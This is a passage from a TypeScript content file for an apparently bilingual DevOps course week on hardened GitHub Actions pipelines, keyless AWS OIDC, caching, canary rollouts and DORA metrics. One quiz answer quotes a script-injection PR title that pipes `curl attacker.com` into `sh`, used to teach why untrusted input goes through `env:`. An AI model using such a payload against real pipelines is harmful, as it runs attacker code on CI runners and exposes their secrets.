import { defineWeek, type LabLesson } from '@/content/schema';

export const week08 = defineWeek<LabLesson>({
  week: 8,
  phase: 2,
  title: {
    vi: 'CI/CD Pipelines, Keyless OIDC, Canary & Chỉ số DORA',
    en: 'CI/CD Pipelines, Keyless OIDC, Canary Rollouts & DORA Metrics',
  },
  subtitle: {
    vi: 'Xây pipeline GitHub Actions nhanh và tối thiểu quyền, xác thực AWS không khóa tĩnh bằng OIDC, quảng bá artifact bất biến và đo tốc độ/ổn định theo DORA.',
    en: 'Design fast, least-privilege GitHub Actions pipelines with layer caching, keyless AWS OIDC federation, immutable artifact promotion, canary rollouts, and DORA metrics.',
  },
  shortLabel: {
    vi: 'CI/CD & DORA',
    en: 'CI/CD & DORA',
  },
  topicKey: 'CI/CD',
  lessonTopic: 'CI/CD & DORA',
  focusPatterns: ['Build-Once Promote-Many', 'Least-Privilege OIDC', 'Progressive Rollout', 'DORA Feedback Loop'],
  prerequisites: [3, 4, 5],
  mindmap: { cx: 540, y: 432 },
  resourceIds: [
    'do-gha-docs',
    'do-gha-oidc',
    'do-gha-security',
    'do-dora',
    'do-trivy-docs',
    'do-owasp-cicd',
  ],
  capsule: {
    title: {
      vi: 'Postmortem: Deploy big-bang không có canary và auto-rollback gây sập 42 phút',
      en: 'Postmortem: Big-Bang Deploy Without Canary or Auto-Rollback Causes 42-Minute Outage',
    },
    category: 'Postmortem',
    durationMinutes: 25,
    keyPoints: [
      {
        vi: 'Pipeline đẩy thẳng image `:latest` (không build-once digest) lên 100% traffic cùng lúc; một lỗi regex thanh toán khiến HTTP 5xx nhảy lên 38%.',
        en: 'The pipeline pushed a mutable `:latest` image straight to 100% of production traffic; a checkout validation bug drove 5xx errors to 38%.',
      },
      {
        vi: 'Vì không có smoke test sau deploy, không canary 5% và không giữ artifact trước đó, đội phải rebuild lại từ commit cũ mất 42 phút mới phục hồi.',
        en: 'Without post-deploy smoke checks, a 5% canary slice, or immutable rollback artifacts, teams had to rebuild an older commit — burning 42 minutes of MTTR.',
      },
      {
        vi: 'Bài học DORA: tốc độ (Deploy Frequency) và độ tin cậy (CFR / Recovery Time) **tăng cùng nhau** khi release lô nhỏ có rollback tự động.',
        en: 'DORA lesson: delivery speed and stability **move together** when teams ship small batches gated by automated progressive rollouts.',
      },
      {
        vi: 'Biện pháp sửa gốc: build 1 lần theo commit SHA/digest, promote staging → prod, canary 5% → 25% → 100% kèm auto-rollback nếu 5xx > 1% trong 3 phút.',
        en: 'Root fix: build once by digest, promote identical artifacts staging → prod, shift 5% → 25% → 100%, and auto-rollback if 5xx exceeds 1% for 3 minutes.',
      },
    ],
    interviewPrompt: {
      vi: 'Một CTO nói: "Để giảm Change Failure Rate, ta chỉ nên deploy 1 tháng 1 lần cho kỹ." Hãy phản biện bằng dữ liệu DORA và đề xuất cơ chế giảm rủi ro mỗi lần release.',
      en: 'A CTO argues: "To lower our Change Failure Rate, let’s deploy once a month." Push back using DORA research and propose concrete pipeline guardrails.',
    },
    resourceIds: ['do-dora', 'do-gha-docs', 'do-postmortems-gh'],
  },
  theory: {
    readMinutes: 20,
    diagramKey: 'do-cicd-dora',
    mentalModel: {
      vi: 'Pipeline CI/CD không phải là tập hợp lệnh Bash rời rạc; nó là **nhà máy sản xuất phần mềm bảo mật** biến commit thành giá trị chạy trên production theo đúng 4 nguyên lý: (1) **Nhanh & tái lập** (cache đúng tầng, chạy song song matrix), (2) **Tối thiểu quyền** (pin SHA, `permissions` hẹp, OIDC thay static key), (3) **Build 1 lần – Promote nhiều môi trường** (cùng digest từ staging lên prod), và (4) **Giảm bán kính nổ** (canary/blue-green + tự rollback, đo bằng 4 chỉ số DORA).',
      en: 'A CI/CD pipeline is not a pile of ad-hoc shell steps — it is a **hardened software factory** guided by four principles: (1) **fast & deterministic** (caching, parallel matrix), (2) **least privilege** (SHA-pinned actions, scoped `permissions`, keyless OIDC), (3) **build once, promote many** (same immutable digest across environments), and (4) **bounded blast radius** (canary/blue-green auto-rollback measured by the four DORA metrics).',
    },
    analogy: {
      vi: 'Giống dây chuyền kiểm tra thực phẩm: thay vì nấu lại món mới ở từng chi nhánh (rebuild per env), nhà bếp trung tâm đóng hộp dán mã lô duy nhất (`sha256`), kiểm định vệ sinh (test + scan), nếm thử 5% bàn trước (canary), và thu hồi đúng mã lô trong 10 giây nếu có vấn đề.',
      en: 'Think of a food supply chain: instead of re-cooking at every branch (rebuilding per env), the central kitchen seals one batch ID (`sha256`), inspects safety (test + scan), serves a 5% tasting table first (canary), and recalls the exact batch in seconds if needed.',
    },
    diagramCaption: {
      vi: 'Luồng GitHub Actions: Commit/PR → Lint, Test, Matrix → Build & Trivy Scan → OIDC Push digest → Staging Approval → Canary Rollout (5%→25%→100%) + vòng phản hồi DORA 4 metrics.',
      en: 'GitHub Actions flow: Commit/PR → Lint/Test Matrix → Build & Trivy Scan → Keyless OIDC digest push → Staging Approval → Canary Rollout (5%→25%→100%) feeding the four DORA metrics.',
    },
    whenToUse: [
      {
        signal: {
          vi: 'Pipeline chạy lặp lại trên nhiều phiên bản Node/Python/OS hoặc nhiều dịch vụ',
          en: 'Repeated CI checks across runtimes, OSes, or microservices',
        },
        pattern: 'Matrix + Reusable Workflows',
        complexity: 'DRY · parallel runners',
        why: {
          vi: 'Loại bỏ copy-paste YAML giữa 20 repo và giảm tổng thời gian phản hồi PR.',
          en: 'Eliminates YAML drift across repos while cutting PR wait time via parallelism.',
        },
      },
      {
        signal: {
          vi: 'Repo đang cất `AWS_ACCESS_KEY_ID` tĩnh trong GitHub Secrets',
          en: 'Long-lived `AWS_ACCESS_KEY_ID` secrets stored in CI settings',
        },
        pattern: 'Keyless OIDC Federation',
        complexity: '15–60 min STS token',
        why: {
          vi: 'Loại bỏ khóa dài hạn có thể rò rỉ; IAM trust ràng buộc chặt theo repo/branch/env.',
          en: 'Eliminates static key leakage by binding short-lived STS tokens to exact repo/branch claims.',
        },
      },
      {
        signal: {
          vi: 'Cần đảm bảo code chạy trên staging giống 100% từng bit với production',
          en: 'Guaranteeing production runs the exact tested artifact from staging',
        },
        pattern: 'Build-Once Promote-Many',
        complexity: 'Immutable @sha256 digest',
        why: {
          vi: 'Chặn sai lệch dependency khi npm/pip pull bản patch khác giữa 2 lần build.',
          en: 'Prevents dependency drift between separate staging and production builds.',
        },
      },
      {
        signal: {
          vi: 'Thay đổi quan trọng dễ làm sập toàn bộ user ngay giây đầu sau release',
          en: 'Risky changes impacting 100% of users simultaneously on deploy',
        },
        pattern: 'Canary / Blue-Green Rollout',
        complexity: '5% → 25% → 100% + abort',
        why: {
          vi: 'Giới hạn ảnh hưởng trong nhóm nhỏ và tự quay lại digest cũ khi error rate tăng.',
          en: 'Limits user exposure while automatically reverting to the prior digest on SLO breach.',
        },
      },
    ],
    coreTemplate: {
      title: {
        vi: 'GitHub Actions Chuẩn Bảo mật (Least-Privilege + Cache + OIDC + Gate)',
        en: 'Hardened GitHub Actions Workflow (Least-Privilege + Cache + OIDC)',
      },
      code: `name: ci-cd-pipeline
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af # v4.1.0
        with: { node-version: 22, cache: npm }
      - run: npm ci && npm test

  publish-and-deploy:
    needs: test
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
      packages: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: aws-actions/configure-aws-credentials@ececac1a45f3b08a01d2dd070d28d111c5fe6722 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-prod-deploy
          aws-region: ap-southeast-1
      - name: Deploy immutable SHA digest
        run: ./scripts/deploy-canary.sh "\${{ github.sha }}"`,
    },
    dryRun: {
      input: 'Event: "PR merged to main; payment bug causes 4% 5xx during 5% canary phase"',
      steps: [
        {
          vi: 'Job `test` chạy song song unit test + lint + build với dependency cache hoàn tất trong ~90s.',
          en: 'The `test` job completes unit tests, linting, and cached build in ~90 seconds.',
        },
        {
          vi: 'Job `publish-and-deploy` xin STS token OIDC 15 phút (ràng buộc `sub: repo:org/api:environment:production`), push image đúng digest và kích hoạt canary 5%.',
          en: 'Deployment requests a 15-minute OIDC STS token scoped to the `production` environment, pushes the immutable digest, and routes 5% canary traffic.',
        },
        {
          vi: 'Sau 2 phút, Prometheus báo 5xx ratio ở canary là `4.0%` (vượt ngưỡng `1.0%`), trong khi 95% người dùng bản cũ vẫn `0.05%`.',
          en: 'Two minutes in, Prometheus shows canary 5xx ratio at `4.0%` (breaching `1.0%`), while 95% on baseline stays at `0.05%`.',
        },
        {
          vi: 'Pipeline tự động chuyển weight canary về `0%`, giữ nguyên bản cũ, đóng deploy fail và bắn thông báo Slack kèm SHA gây lỗi (MTTR < 3 phút).',
          en: 'The rollout automatically resets canary weight to `0%`, keeps baseline intact, marks the run failed, and alerts Slack with the offending SHA (MTTR < 3 min).',
        },
      ],
      output: '95% traffic unaffected · Auto-rollback < 3 min · Zero static AWS keys used',
    },
    pitfalls: [
      {
        vi: 'Dùng `cancel-in-progress: true` cho job **deploy production** → 2 commit liên tiếp làm commit sau cắt ngang giữa lúc commit trước đang chạy DB migration!',
        en: 'Setting `cancel-in-progress: true` on **production deploy jobs** aborts in-flight migrations or half-applied rollouts when a second merge lands.',
      },
      {
        vi: 'Nội suy trực tiếp `\${{ github.event.pull_request.title }}` trong block `run:` → lỗ hổng **command injection** nghiêm trọng (pwn request).',
        en: 'Interpolating `\${{ github.event.pull_request.title }}` directly inside `run:` shells creates a critical **script injection** vulnerability.',
      },
      {
        vi: 'Dùng third-party action theo tag trôi nổi (`@v3` hoặc `@main`) thay vì commit SHA 40 ký tự → dễ dính tấn công supply-chain nếu repo bị chiếm quyền.',
        en: 'Referencing third-party actions by mutable tags (`@v3`/`@main`) instead of 40-char commit SHAs exposes pipelines to tag-hijacking attacks.',
      },
      {
        vi: 'Nhầm lẫn giữa CI build nhanh với an toàn bằng cách bỏ hẳn bước scan secret/CVE hoặc rebuild image mới khác nhau cho staging và prod.',
        en: 'Speeding up CI by dropping scans or rebuilding separate staging vs prod images destroys artifact fidelity and supply-chain assurance.',
      },
    ],
    deepDiveSections: [
      {
        id: 'do-w8-gha-architecture',
        title: {
          vi: 'Cấu trúc GitHub Actions: Jobs, Matrix, Concurrency & Reusable Workflows',
          en: 'GitHub Actions Architecture: Jobs, Matrix, Concurrency & Reuse',
        },
        explanation: {
          vi: 'Mỗi `job` chạy trên một runner VM cô lập nên giao tiếp giữa job chỉ đi qua `outputs` hoặc `artifacts` (không dùng chung filesystem). Tách `ci.yml` (test/lint nhanh trên mọi PR) và reusable workflow (`workflow_call`) giúp chuẩn hóa quy trình build/scan/deploy trên toàn bộ tổ chức.',
          en: 'Every `job` executes on a fresh runner VM, sharing state solely through `outputs` or uploaded `artifacts`. Combining fast PR workflows with organization-wide reusable workflows (`workflow_call`) eliminates drift across dozens of repositories.',
        },
        bullets: [
          {
            vi: 'Đặt `permissions: read-all` hoặc `contents: read` ở cấp workflow và chỉ mở thêm `id-token: write` / `packages: write` ở đúng job cần dùng.',
            en: 'Default workflow `permissions` to `contents: read` and elevate `id-token: write` only on the narrow deploy job.',
          },
          {
            vi: 'Dùng `concurrency` hủy PR run cũ tiết kiệm runner minutes, nhưng luôn đặt `cancel-in-progress: false` cho môi trường staging/prod.',
            en: 'Cancel superseded PR runs via `concurrency`, while keeping `cancel-in-progress: false` for stateful deploys.',
          },
          {
            vi: 'Dùng `fail-fast: false` trong `strategy.matrix` khi muốn thu thập kết quả đầy đủ của mọi phiên bản Node/Python dù 1 bản lỗi.',
            en: 'Set `fail-fast: false` when you want complete compatibility signals across every matrix cell.',
          },
        ],
        keyInsight: {
          vi: 'Truyền dữ liệu từ `github.event.*` vào script qua biến môi trường (`env:`), tuyệt đối không nội suy thẳng vào `run:`.',
          en: 'Pass untrusted `github.event.*` strings through `env:` bindings — never interpolate them inline into `run:` shell blocks.',
        },
      },
      {
        id: 'do-w8-caching',
        title: {
          vi: 'Tối ưu Tốc độ CI: Dependency Cache & BuildKit Layer Cache',
          en: 'CI Speed Engineering: Dependency & BuildKit Layer Caching',
        },
        explanation: {
          vi: 'CI chậm hơn 10 phút làm lập trình viên gom nhiều commit thành PR khổng lồ — trực tiếp kéo xấu Lead Time và CFR. Chiến lược cache đúng tầng giúp rút thời gian build từ 8–12 phút xuống dưới 2–3 phút mà không đánh đổi độ chính xác.',
          en: 'Pipelines slower than 10 minutes tempt engineers into giant batched PRs, worsening Lead Time and CFR. Layered dependency and BuildKit caching commonly slashes CI runtime from 10+ minutes to under 3.',
        },
        bullets: [
          {
            vi: 'Khóa cache (`key`) luôn hash từ lockfile (`package-lock.json`, `poetry.lock`, `go.sum`) kèm `restore-keys` fallback.',
            en: 'Key caches on lockfile hashes (`package-lock.json`, `go.sum`, `uv.lock`) with prefix `restore-keys`.',
          },
          {
            vi: 'Docker BuildKit hỗ trợ `cache-from: type=gha` và `cache-to: type=gha,mode=max` để tái sử dụng cả các stage trung gian (`builder`).',
            en: 'BuildKit supports `cache-from/to: type=gha,mode=max` to cache intermediate multi-stage build layers.',
          },
          {
            vi: 'Đặt lệnh rẻ và fail nhanh (lint, format, typecheck, secret scan) chạy song song hoặc trước Docker build nặng.',
            en: 'Run fast checks (lint, typecheck, unit tests, secret scan) before expensive container builds or E2E suites.',
          },
        ],
        keyInsight: {
          vi: 'Không bao giờ dùng chung cache key ghi được từ fork PR vào nhánh `main` (chống cache poisoning).',
          en: 'Never let untrusted fork PRs populate caches consumed by trusted `main` release builds (cache poisoning risk).',
        },
      },
      {
        id: 'do-w8-oidc',
        title: {
          vi: 'Xác thực Keyless với AWS OIDC (Xóa sổ Static Access Keys)',
          en: 'Keyless AWS Authentication via GitHub Actions OIDC',
        },
        explanation: {
          vi: 'Static AWS IAM access key trong CI secrets tồn tại vô thời hạn, không tự xoay vòng và chỉ cần rò rỉ một lần là mất cả account. Với OpenID Connect (OIDC), GitHub ký một JWT ngắn hạn chứa danh tính `repo`, `branch` và `environment`, AWS STS kiểm chứng chữ ký rồi cấp session token tạm thời 15–60 phút.',
          en: 'Static IAM keys in CI secrets live indefinitely and require manual rotation. With OIDC, GitHub signs a short-lived JWT identifying the exact `repo`, `branch`, and `environment`; AWS STS validates it and issues 15–60 minute credentials.',
        },
        bullets: [
          {
            vi: 'Trong AWS IAM Trust Policy, luôn kiểm tra cả `aud` (`sts.amazonaws.com`) **lẫn** `sub` chặt (`repo:org/app:environment:production`), tuyệt đối cấm wildcard `repo:org/*`.',
            en: 'Constrain IAM trust policies on both `aud` (`sts.amazonaws.com`) and exact `sub` (`repo:org/app:environment:production`) — never `repo:org/*`.',
          },
          {
            vi: 'Gắn deploy role với GitHub `Environment` có Required Reviewers để tách quyền PR thường khỏi production.',
            en: 'Bind prod IAM roles to protected GitHub `Environments` requiring human review before issuing tokens.',
          },
          {
            vi: 'Tạo role riêng cho `plan` (read-only) và `apply` (write hẹp theo prefix/service) — nguyên tắc phân tách quyền.',
            en: 'Split read-only PR-plan roles from narrowly scoped deployment roles.',
          },
        ],
        keyInsight: {
          vi: 'Nếu trust policy thiếu điều kiện `sub` theo repo/branch, bất kỳ repo GitHub nào trên thế giới cũng có thể assume IAM role của bạn!',
          en: 'Omitting a tight `sub` condition in your AWS trust policy can allow unrelated GitHub repositories to assume your IAM role!',
        },
      },
      {
        id: 'do-w8-rollouts-dora',
        title: {
          vi: 'Chiến lược Deploy Progressive & Bốn Chỉ số DORA',
          en: 'Progressive Deployment Strategies & the Four DORA Metrics',
        },
        explanation: {
          vi: 'Rolling update đơn thuần chưa đủ cho API doanh thu cao khi một bug logic chỉ lộ ra dưới tải thật. Blue-Green giữ 2 môi trường song song để cắt mạch tức thì, còn Canary chia nhỏ 5% → 25% → 100% traffic dựa trên error rate/p99 thực tế. Bốn chỉ số DORA đo lường sức khỏe toàn bộ chuỗi giao hàng.',
          en: 'Plain rolling updates can expose 100% of users to subtle logic bugs before alerts trigger. Blue-Green swaps identical environments instantaneously, while Canary shifts 5% → 25% → 100% gated by live SLIs. The four DORA metrics track end-to-end delivery health.',
        },
        bullets: [
          {
            vi: 'Tốc độ: **Deployment Frequency** (tần suất ra prod) và **Lead Time for Changes** (commit → chạy prod).',
            en: 'Throughput: **Deployment Frequency** and **Lead Time for Changes** (commit to production).',
          },
          {
            vi: 'Ổn định: **Change Failure Rate** (tỷ lệ deploy gây rollback/sự cố) và **Failed Deployment Recovery Time** (MTTR).',
            en: 'Stability: **Change Failure Rate (CFR)** and **Failed Deployment Recovery Time**.',
          },
          {
            vi: 'Với **schema DB**, luôn áp dụng mẫu **Expand → Migrate → Contract** (backward-compatible) để blue-green/canary có thể rollback an toàn.',
            en: 'Use **Expand → Migrate → Contract** DB migrations so both old and new versions stay compatible during rollback.',
          },
        ],
        complexityTable: [
          { operation: 'Rolling Update', average: 'Low cost (1×)', worst: 'Slow partial abort', note: { vi: 'Mặc định tốt cho app nội bộ/stateless vừa', en: 'Good default for standard stateless services' } },
          { operation: 'Blue-Green', average: 'High cost (2×)', worst: 'Instant switchback', note: { vi: 'Phù hợp khi cần smoke test bản mới 100%', en: 'Ideal for full-fleet verification and instant cutback' } },
          { operation: 'Canary', average: 'Moderate cost', worst: 'Limits blast radius (5%)', note: { vi: 'Tốt nhất cho API traffic cao kèm SLI tự động', en: 'Best for high-traffic APIs with automated SLI gates' } },
        ],
        keyInsight: {
          vi: 'Deploy code an toàn chỉ là một nửa — nếu DB migration phá tương thích ngược, nút rollback code sẽ không cứu được production.',
          en: 'Code rollback only works when database migrations remain backward-compatible across both active versions.',
        },
      },
    ],
    blogQuotes: [
      {
        id: 'do-w8-q1',
        quote: {
          vi: 'Các tổ chức hiệu suất cao không đánh đổi tốc độ lấy độ ổn định — họ cải thiện đồng thời cả tần suất triển khai lẫn tỷ lệ lỗi thay đổi.',
          en: 'High-performing teams do not trade speed for stability; they excel at deployment frequency, lead time, change failure rate, and recovery time together.',
        },
        takeaway: {
          vi: 'Từ báo cáo DORA: lô thay đổi nhỏ + test/deploy tự động giúp phát hiện và khắc phục lỗi nhanh hơn gấp nhiều lần.',
          en: 'Core DORA finding: small batches and automated pipelines lower risk and compress recovery time simultaneously.',
        },
        sourceName: 'DORA Research',
        articleTitle: 'Accelerate State of DevOps Metrics',
        url: 'https://dora.dev/',
        resourceId: 'do-dora',
      },
      {
        id: 'do-w8-q2',
        quote: {
          vi: 'OpenID Connect cho phép workflow yêu cầu token đám mây ngắn hạn trực tiếp từ nhà cung cấp thay vì lưu trữ secret dài hạn trong repository.',
          en: 'OpenID Connect lets workflows request short-lived cloud access tokens directly from the cloud provider instead of storing long-lived secrets in GitHub.',
        },
        takeaway: {
          vi: 'Luôn ưu tiên OIDC kèm IAM trust condition chặt theo `sub` và GitHub Environment trên mọi repo mới.',
          en: 'Adopt OIDC with strict repository/environment `sub` claims as the baseline for all cloud CI/CD deployments.',
        },
        sourceName: 'GitHub Docs',
        articleTitle: 'Security Hardening with OpenID Connect',
        url: 'https://docs.github.com/en/actions/deployment/security-hardening-your-deployments/about-security-hardening-with-openid-connect',
        resourceId: 'do-gha-oidc',
      },
    ],
    miniQuiz: [
      {
        id: 'do-w8-mq1',
        question: {
          vi: 'Tại sao câu lệnh `run: echo "PR title: ${{ github.event.pull_request.title }}"` lại là lỗ hổng bảo mật nghiêm trọng?',
          en: 'Why is `run: echo "PR title: ${{ github.event.pull_request.title }}"` a severe security vulnerability?',
        },
        answer: {
          vi: 'GitHub thay chuỗi nguyên văn vào script Bash trước khi chạy — kẻ tấn công chỉ cần đặt tiêu đề PR chứa `"; curl attacker.com | sh; #` để thực thi mã tùy ý trên runner (script injection). Hãy gán qua `env:`.',
          en: 'Expressions expand directly into Bash before execution, enabling shell injection via crafted PR titles. Bind untrusted inputs through `env:` instead.',
        },
      },
      {
        id: 'do-w8-mq2',
        question: {
          vi: 'Vì sao chiến lược "Build một lần ở staging, rebuild lại lần nữa ở prod" dễ gây sự cố dù cùng một nhánh Git?',
          en: 'Why can rebuilding an image for production from the same Git commit break even after staging passed?',
        },
        answer: {
          vi: 'Các base image mutable (`node:22`), gói OS (`apt upgrade`), hoặc dependency không pin lockfile có thể kéo phiên bản khác ở lần build thứ hai. Phải promote đúng `@sha256` digest đã test.',
          en: 'Mutable base images, OS upgrades, or floating dependencies pull different bits on rebuild. Promote the exact tested `@sha256` digest.',
        },
      },
      {
        id: 'do-w8-mq3',
        question: {
          vi: 'Đội bạn deploy 10 lần/ngày (tốt) nhưng CFR = 35% và recovery mất 2 giờ. Bạn thêm cổng kiểm soát nào trước tiên?',
          en: 'Your team deploys 10×/day yet suffers a 35% Change Failure Rate and 2-hour recovery. What guardrail comes first?',
        },
        answer: {
          vi: 'Ưu tiên giảm bán kính nổ và MTTR bằng canary/progressive rollout + auto-rollback theo 5xx/latency SLI, smoke test tự động trên staging và migration DB backward-compatible.',
          en: 'Cut blast radius and MTTR first with automated smoke tests, canary rollouts with SLI auto-rollback, and backward-compatible DB migrations.',
        },
      },
    ],
    resourceIds: ['do-gha-docs', 'do-gha-oidc', 'do-gha-security', 'do-dora'],
  },
  lessons: [
    {
      kind: 'lab',
      id: 'devops-w8-gha-matrix-reusable',
      day: 0,
      title: 'Drill: GitHub Actions Matrix & Reusable CI Workflow',
      difficulty: 'Easy',
      pattern: 'Build-Once Promote-Many',
      exerciseType: 'drill',
      timeboxMinutes: 30,
      referenceUrl: 'https://docs.github.com/en/actions/sharing-automations/reusing-workflows',
      referenceSource: 'GitHub Docs',
      objective: {
        vi: 'Viết một reusable workflow (`workflow_call`) chạy lint và unit test theo matrix Node 20/22 với `permissions` tối thiểu và `concurrency` hủy run PR cũ.',
        en: 'Author a reusable `workflow_call` template running lint and tests across a Node 20/22 matrix with scoped `permissions` and PR `concurrency` cancellation.',
      },
      environment: 'GitHub Actions · act (optional local runner) · actionlint',
      prerequisites: [
        { vi: 'Có repo GitHub (hoặc chạy kiểm thử cục bộ bằng `actionlint`).', en: 'GitHub repo or local `actionlint` CLI.' },
        { vi: 'Hiểu cú pháp YAML cơ bản và quy tắc branching Tuần 3.', en: 'Basic YAML syntax and PR workflows from Week 3.' },
      ],
      steps: [
        { vi: 'Tạo `.github/workflows/reusable-node-ci.yml` khai báo trigger `workflow_call`, `permissions: contents: read` và matrix `node: [20, 22]`.', en: 'Create `.github/workflows/reusable-node-ci.yml` with `workflow_call`, `contents: read`, and a `node: [20, 22]` matrix.' },
        { vi: 'Tạo `.github/workflows/pr.yml` gọi lại reusable workflow đó kèm `concurrency` `cancel-in-progress: true`.', en: 'Create `.github/workflows/pr.yml` calling the reusable workflow with PR `concurrency` cancellation.' },
        { vi: 'Kiểm tra cú pháp và lỗi bảo mật phổ biến bằng `actionlint` (hoặc push lên nhánh PR).', en: 'Lint workflow expressions and syntax via `actionlint` (or open a draft PR).' },
      ],
      configSkeleton: {
        filename: '.github/workflows/reusable-node-ci.yml',
        language: 'yaml',
        code: `name: reusable-node-ci
on:
  workflow_call:
    inputs:
      working-directory:
        type: string
        default: "."

permissions:
  contents: read

jobs:
  verify:
    runs-on: ubuntu-latest
    strategy:
      fail-fast: false
      matrix:
        node: ["20", "22"]
    defaults:
      run:
        working-directory: \${{ inputs.working-directory }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci && npm run lint && npm test`,
      },
      verificationChecks: [
        {
          command: 'actionlint .github/workflows/reusable-node-ci.yml',
          expected: { vi: 'Exit code `0`, không báo lỗi cú pháp hay expression sai kiểu.', en: 'Exits `0` with zero syntax or expression-type errors.' },
        },
        {
          command: 'grep -n "permissions:" .github/workflows/reusable-node-ci.yml',
          expected: { vi: 'Có khai báo `permissions:` tối thiểu ở cấp workflow (`contents: read`).', en: 'Confirms explicit minimal workflow-level `permissions:` declaration.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Tại sao job gọi `workflow_call` lại báo lỗi không đọc được secret từ repo chính?', en: 'Why can a called reusable workflow not access caller repository secrets by default?' },
          answer: { vi: 'GitHub cô lập secret theo nguyên tắc tối thiểu quyền; bạn phải khai báo `secrets:` rõ ràng (hoặc tránh `secrets: inherit` trừ repo nội bộ tin cậy cao).', en: 'Secrets are isolated by default; declare explicit named `secrets:` inputs instead of blanket `secrets: inherit`.' },
        },
        {
          question: { vi: 'Làm sao tìm nhanh commit SHA mới nhất khi pin third-party action?', en: 'How do you look up the exact 40-char commit SHA to pin an action tag?' },
          answer: { vi: 'Dùng `git ls-remote https://github.com/actions/checkout refs/tags/v4.2.2` hoặc công cụ `pinact` / Dependabot `github-actions` để tự động tạo PR cập nhật.', en: 'Query with `git ls-remote` or automate pinning and updates via `pinact` and Dependabot.' },
        },
      ],
      tools: ['do-tool-gh-actions', 'do-tool-git'],
      hint: {
        vi: 'Gắn comment phiên bản (vd `# v4.2.2`) ngay sau SHA pin để Dependabot và reviewer dễ đọc.',
        en: 'Keep a human-readable version comment (e.g. `# v4.2.2`) beside pinned commit SHAs for clean reviews.',
      },
      edgeCases: [
        { vi: 'Bỏ quên `fail-fast: false` làm hủy ngang job Node 22 khi Node 20 lỗi, che mất thông tin debug.', en: 'Default `fail-fast: true` aborts sibling matrix cells early, hiding multi-version regressions.' },
        { vi: 'Dùng `pull_request_target` kết hợp checkout PR code có thể trao secrets repo cho fork không tin cậy.', en: 'Checking out untrusted fork code inside `pull_request_target` exposes repo secrets to attackers.' },
        { vi: 'Quên đặt `timeout-minutes` (mặc định là 360 phút!) gây lãng phí lớn nếu một test treo vô hạn.', en: 'Missing `timeout-minutes` lets hung tests burn up to 6 hours of runner quota.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-caching-layers',
      day: 1,
      title: 'Drill: Dependency & Docker BuildKit Layer Caching in CI',
      difficulty: 'Easy',
      pattern: 'Build-Once Promote-Many',
      exerciseType: 'drill',
      timeboxMinutes: 30,
      referenceUrl: 'https://docs.docker.com/build/ci/github-actions/cache/',
      referenceSource: 'Docker Docs',
      objective: {
        vi: 'Tăng tốc job build container trong GitHub Actions bằng `docker/build-push-action` kèm `cache-from`/`cache-to: type=gha,mode=max` và đo chênh lệch cold vs warm build.',
        en: 'Accelerate Docker CI builds using BuildKit GitHub Actions cache (`type=gha,mode=max`) and benchmark cold versus warm build duration.',
      },
      environment: 'GitHub Actions · Docker Buildx · Dockerfile multi-stage',
      prerequisites: [
        { vi: 'Có Dockerfile multi-stage tối ưu thứ tự COPY lockfile từ Tuần 5.', en: 'Multi-stage Dockerfile ordering lockfile `COPY` before source copy (Week 5).' },
        { vi: 'Hiểu BuildKit layer invalidation.', en: 'Basic understanding of Docker layer cache invalidation.' },
      ],
      steps: [
        { vi: 'Thêm `docker/setup-buildx-action` và `docker/build-push-action` với `cache-from: type=gha` và `cache-to: type=gha,mode=max`.', en: 'Configure `setup-buildx-action` and `build-push-action` with `type=gha,mode=max` cache.' },
        { vi: 'Chạy build lần 1 (cold) ghi lại thời gian `npm ci`/`pip install`.', en: 'Run the first cold build and record dependency-install duration.' },
        { vi: 'Sửa 1 dòng trong `src/` (không chạm lockfile), chạy build lần 2 (warm) và xác nhận `CACHED` hits ở stage cài package.', en: 'Edit one source file (leaving lockfile untouched), re-run, and confirm `CACHED` layer hits.' },
      ],
      configSkeleton: {
        filename: '.github/workflows/docker-cache.yml',
        language: 'yaml',
        code: `jobs:
  build-image:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: docker/setup-buildx-action@b5ca514318bd6ebac0fb2aedd5d36ec1b5c232a2
      - uses: docker/build-push-action@263435318d21b8e681c14492fe198d362a7d2c83
        with:
          context: .
          push: false
          tags: local/app:\${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max`,
      },
      verificationChecks: [
        {
          command: 'actionlint .github/workflows/docker-cache.yml',
          expected: { vi: 'Không báo lỗi schema hoặc YAML.', en: 'Passes cleanly with exit code 0.' },
        },
        {
          command: 'grep -E "cache-from|cache-to|timeout-minutes" .github/workflows/docker-cache.yml',
          expected: { vi: 'Xác nhận đủ `cache-from: type=gha`, `cache-to: type=gha,mode=max` và `timeout-minutes`.', en: 'Confirms BuildKit GHA cache directives and explicit job timeout.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Vì sao thiếu `mode=max` thì stage `builder` vẫn bị build lại từ đầu mỗi lần chạy CI?', en: 'Why does leaving off `mode=max` still rebuild the `builder` stage on every run?' },
          answer: { vi: 'Mặc định `mode=min` chỉ export layer của **final runtime stage**, bỏ sót toàn bộ intermediate layers biên dịch trong `builder`.', en: 'Default `mode=min` exports only final-stage layers, discarding cached intermediate build layers.' },
        },
        {
          question: { vi: 'Cache GHA có giới hạn dung lượng 10 GB mỗi repo — nên tránh cache thứ gì?', en: 'With GitHub Actions’ 10 GB repo cache cap, what should stay out of cache?' },
          answer: { vi: 'Tránh cache file binary tạm, artifact test video lớn hoặc nhiều branch tạo cache riêng biệt không scope.', en: 'Exclude transient build dumps, large media fixtures, and unbounded per-commit cache keys.' },
        },
      ],
